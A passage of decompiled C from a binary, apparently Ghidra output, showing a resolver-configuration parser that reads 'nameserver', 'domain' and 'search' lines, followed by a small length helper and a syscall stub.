              (((byte)(*(char *)(lVar8 + 8) - 0x30U) < 10 || (*(char *)(lVar8 + 8) == '.')))) &&
             (uVar9 = FUN_0040cfb0((char *)(lVar8 + 8),&local_340,10),
             local_340 != (char *)(lVar8 + 8))) {
            if (0x3c < uVar9) {
              uVar9 = 0x3c;
            }
            *(int *)(param_1 + 0x60) = (int)uVar9;
          }
        }
        else {
          iVar5 = FUN_0040dbb0(local_248,"nameserver",10);
          if ((iVar5 == 0) && (bVar2 = (int)local_240[2] - 9U < 5, bVar2 || local_240[2] == ' ')) {
            if (iVar15 < 3) {
              uVar12 = (uint)local_240[3];
              pcVar14 = local_240 + 3;
              if (4 < uVar12 - 9) goto LAB_00408733;
              do {
                do {
                  uVar12 = (uint)pcVar14[1];
                  pcVar14 = pcVar14 + 1;
                } while (uVar12 - 9 < 5);
LAB_00408733:
              } while ((char)uVar12 == ' ');
              pcVar13 = pcVar14;
              uVar6 = uVar12;
              local_340 = pcVar14;
              bVar3 = false;
              if ((char)uVar12 != '\0') {
                while ((4 < uVar12 - 9 && ((char)uVar6 != ' '))) {
                  bVar1 = pcVar13[1];
                  uVar6 = (uint)bVar1;
                  pcVar13 = pcVar13 + 1;
                  local_340 = pcVar13;
                  if (bVar1 == 0) goto LAB_00408783;
                  uVar12 = (uint)(char)bVar1;
                  local_350 = pcVar13;
                  bVar3 = bVar2 || local_240[2] == ' ';
                }
                local_340 = pcVar14;
                if (bVar3) {
                  local_340 = local_350;
                }
              }
LAB_00408783:
              *pcVar13 = '\0';
              iVar5 = FUN_004104d0((long)iVar15 * 0x1c + param_1,pcVar14,0);
              iVar15 = iVar15 + (uint)(0 < iVar5);
            }
          }
          else if (((param_2 != (undefined1 *)0x0) &&
                   ((iVar5 = FUN_0040dbb0(local_248,"domain",6), iVar5 == 0 ||
                    (iVar5 = FUN_0040dbb0(local_248,"search",6), iVar5 == 0)))) &&
                  (((int)local_242 - 9U < 5 || (local_242 == ' ')))) {
            pcVar14 = &local_241;
            cVar4 = local_241;
            if (4 < (int)local_241 - 9U) goto LAB_00408832;
            do {
              do {
                cVar4 = pcVar14[1];
                pcVar14 = pcVar14 + 1;
              } while ((int)cVar4 - 9U < 5);
LAB_00408832:
            } while (cVar4 == ' ');
            uVar9 = FUN_0040da80(pcVar14);
            if (uVar9 < param_3) {
              FUN_0040e220(param_2,pcVar14,uVar9 + 1);
            }
          }
        }
      }
      goto LAB_00408640;
    }
    FUN_004091f0(pbVar7);
    if (iVar15 == 0) goto LAB_0040891f;
  }
  *(int *)(param_1 + 0x54) = iVar15;
  uVar11 = 0;
LAB_004088db:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar11;
}

// ---- FUN_0040dc20 @ 0040dc20 ----

long FUN_0040dc20(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = FUN_0040d080(param_1,0,param_2);
  lVar2 = lVar1 - param_1;
  if (lVar1 == 0) {
    lVar2 = param_2;
  }
  return lVar2;
}

// ---- FUN_00411c2b @ 00411c2b ----

undefined8 FUN_00411c2b(void)

{
  syscall();
  return 0x9e;
}
